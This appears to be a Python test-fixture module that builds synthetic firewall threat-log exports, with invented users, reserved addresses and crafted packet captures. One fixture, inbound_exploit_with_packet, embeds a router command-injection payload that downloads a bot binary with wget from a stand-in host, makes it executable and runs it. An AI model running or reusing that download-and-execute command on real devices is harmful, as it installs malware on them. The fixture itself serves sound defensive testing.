"""Synthetic Strata Logging Service threat-log exports for tests.

Every value here is invented. Users, hosts and IPs come from reserved/test ranges
(10.0.0.0/8 for internal, RFC 5737 documentation ranges for public) and domains end
in reserved TLDs (.test, .example). Never paste real customer data into this file.
"""
from __future__ import annotations

import base64
import csv
import io
import ipaddress
import struct
from dataclasses import dataclass, field, replace

COLUMNS = [
    "Time Generated", "Severity", "Subtype", "Threat Name Firewall", "Threat ID", "Threat Category",
    "From Zone", "Source Address", "Source User", "To Zone", "Destination Address", "Destination User",
    "Destination Port", "Application", "Direction Of Attack", "File Name", "File Hash", "File Type",
    "URL Domain", "Session ID", "Destination Location", "Source Location", "Prisma Access Location",
    "Packet", "Protocol", "Application Category", "Application Risk", "Application Subcategory",
    "Application Technology", "HTTP Method", "Is Client to Server", "Is Server to Client", "Source Port",
    "Tunneled Application", "Action", "Rule",
]

_session = iter(range(100000, 10_000_000))


@dataclass
class Event:
    """One log row; only the fields a test cares about need to be given.

    As in real SLS exports, DNS-security events carry the queried domain in "File Name".
    """
    time: str = "2026-11-03 09:00:00 UTC"
    severity: str = "Low"
    subtype: str = "spyware"
    threat: str = "Parked:parked-site.test"
    threat_id: str = "109001001"
    category: str = "dns-parked"
    src: str = "10.1.0.10"
    user: str | None = "corp\\alice"
    dst: str = "10.1.255.1"
    from_zone: str = "trust"
    to_zone: str = "trust"
    port: str = "53"
    app: str = "dns-base"
    action: str = "sinkhole"
    rule: str = "intrazone-default"
    url: str | None = None
    file_name: str | None = None
    file_hash: str | None = None
    session: str | None = None
    packet: str | None = None
    location: str = "Test Region"
    src_country: str | None = None
    dst_country: str | None = None
    extra: dict = field(default_factory=dict)

    def row(self) -> dict:
        r = {c: None for c in COLUMNS}
        r.update({
            "Time Generated": self.time, "Severity": self.severity, "Subtype": self.subtype,
            "Threat Name Firewall": self.threat, "Threat ID": self.threat_id, "Threat Category": self.category,
            "From Zone": self.from_zone, "Source Address": self.src, "Source User": self.user,
            "To Zone": self.to_zone, "Destination Address": self.dst, "Destination Port": self.port,
            "Application": self.app, "Direction Of Attack": "client to server", "File Name": self.file_name,
            "File Hash": self.file_hash, "URL Domain": self.url,
            "Session ID": self.session or str(next(_session)), "Prisma Access Location": self.location,
            "Source Location": self.src_country, "Destination Location": self.dst_country,
            "Protocol": "udp" if self.port == "53" else "tcp", "Source Port": "50000",
            "Action": self.action, "Rule": self.rule, "Packet": self.packet,
        })
        r.update(self.extra)
        return r


def to_csv(events: list[Event], columns: list[str] = COLUMNS) -> bytes:
    buf = io.StringIO()
    w = csv.DictWriter(buf, fieldnames=columns, extrasaction="ignore")
    w.writeheader()
    for e in events:
        w.writerow({k: ("" if v is None else v) for k, v in e.row().items()})
    return buf.getvalue().encode()


def to_xlsx(events: list[Event], sheet: str = "Raw Logs") -> bytes:
    from openpyxl import Workbook

    wb = Workbook(write_only=True)
    ws = wb.create_sheet(sheet)
    ws.append(COLUMNS)
    for e in events:
        r = e.row()
        ws.append([r[c] for c in COLUMNS])
    out = io.BytesIO()
    wb.save(out)
    return out.getvalue()


# ---- Ready-made scenarios -------------------------------------------------------------

def at_location(events: list[Event], location: str) -> list[Event]:
    """The same events seen at another Prisma Access location (region, remote network or service connection)."""
    return [replace(e, location=location) for e in events]


def in_month(events: list[Event], month: str) -> list[Event]:
    """The same events moved from November 2026 to another month ("2026-10")."""
    return [replace(e, time=e.time.replace("2026-11", month)) for e in events]

def malware_dns(user="corp\\bob", n=3, day=4) -> list[Event]:
    return [Event(time=f"2026-11-{day:02d} 10:0{i}:00 UTC", severity="Medium", threat="generic:evil-cdn.test",
                  threat_id="109010001", category="dns-malware", user=user, src="10.1.0.20",
                  file_name="evil-cdn.test", action="sinkhole") for i in range(n)]


def proxy_noise(user="corp\\carol", n=60) -> list[Event]:
    domains = ["Proxy:vpn-one.test", "Proxy:vpn-two.test", "Proxy:cdn-tunnel.test"]
    return [Event(time=f"2026-11-{1 + i % 20:02d} 08:{i % 60:02d}:00 UTC", threat=domains[i % 3],
                  category="dns-proxy", user=user, src="10.1.0.30", action="sinkhole") for i in range(n)]


def high_allowed(user="corp\\dave", n=2) -> list[Event]:
    return [Event(time=f"2026-11-05 11:0{i}:00 UTC", severity="High", subtype="vulnerability",
                  threat="Inline Cloud Analyzed CMD Injection Traffic Detection", threat_id="99951",
                  category="inline-cloud-exploit", user=user, src="10.1.0.40", dst="198.51.100.7",
                  to_zone="untrust", port="443", app="web-browsing", action="alert",
                  rule="Internet Access Rule") for i in range(n)]


def inbound_blocked(n=4) -> list[Event]:
    return [Event(time=f"2026-11-06 02:0{i}:00 UTC", severity="Critical", subtype="vulnerability",
                  threat="Router Remote Code Execution Vulnerability", threat_id="91001",
                  category="code-execution", user=None, src=f"203.0.113.{i + 1}", dst="192.0.2.10",
                  from_zone="untrust", to_zone="trust", port="80", app="web-browsing", action="drop",
                  rule="Inbound Rule") for i in range(n)]


def parked_noise(user="corp\\erin", n=5) -> list[Event]:
    return [Event(time=f"2026-11-07 12:0{i}:00 UTC", user=user, src="10.1.0.50") for i in range(n)]


# ---- Packet captures ------------------------------------------------------------------

def pan_packet(src: str, dst: str, payload: bytes, *, sport=40000, dport=80, proto="tcp",
               epoch=1793700000) -> str:
    """Base64 packet as found in the SLS "Packet" column: a 36-byte capture header
    (capture time in seconds at offset 16) followed by an Ethernet frame."""
    if proto == "tcp":
        l4 = struct.pack("!HHIIBBHHH", sport, dport, 1, 0, 0x50, 0x18, 65535, 0, 0) + payload
        ip_proto = 6
    else:
        l4 = struct.pack("!HHHH", sport, dport, 8 + len(payload), 0) + payload
        ip_proto = 17
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(l4), 1, 0, 64, ip_proto, 0,
                     ipaddress.ip_address(src).packed, ipaddress.ip_address(dst).packed) + l4
    frame = b"\x02\x00\x00\x00\x00\x01" + b"\x02\x00\x00\x00\x00\x02" + b"\x08\x00" + ip
    header = struct.pack("!HHI8sI16s", 0x0100, len(frame), 36 + len(frame), b"\0" * 8, epoch, b"\0" * 16)
    return base64.b64encode(header + frame).decode()


def inbound_exploit_with_packet(n=2) -> list[Event]:
    cmd = b"cd /tmp; wget http://198.51.100.9:800/bot.mipsel; chmod +x bot.mipsel; ./bot.mipsel"
    return [Event(time=f"2026-11-08 03:0{i}:00 UTC", severity="Critical", subtype="vulnerability",
                  threat="Router Command Injection Vulnerability", threat_id="91002", category="code-execution",
                  user=None, src=f"203.0.113.{50 + i}", dst="192.0.2.20", from_zone="untrust", to_zone="trust",
                  port="80", app="web-browsing", action="reset-both", rule="Inbound Rule",
                  packet=pan_packet(f"203.0.113.{50 + i}", "192.0.2.20", cmd, sport=41000 + i))
            for i in range(n)]
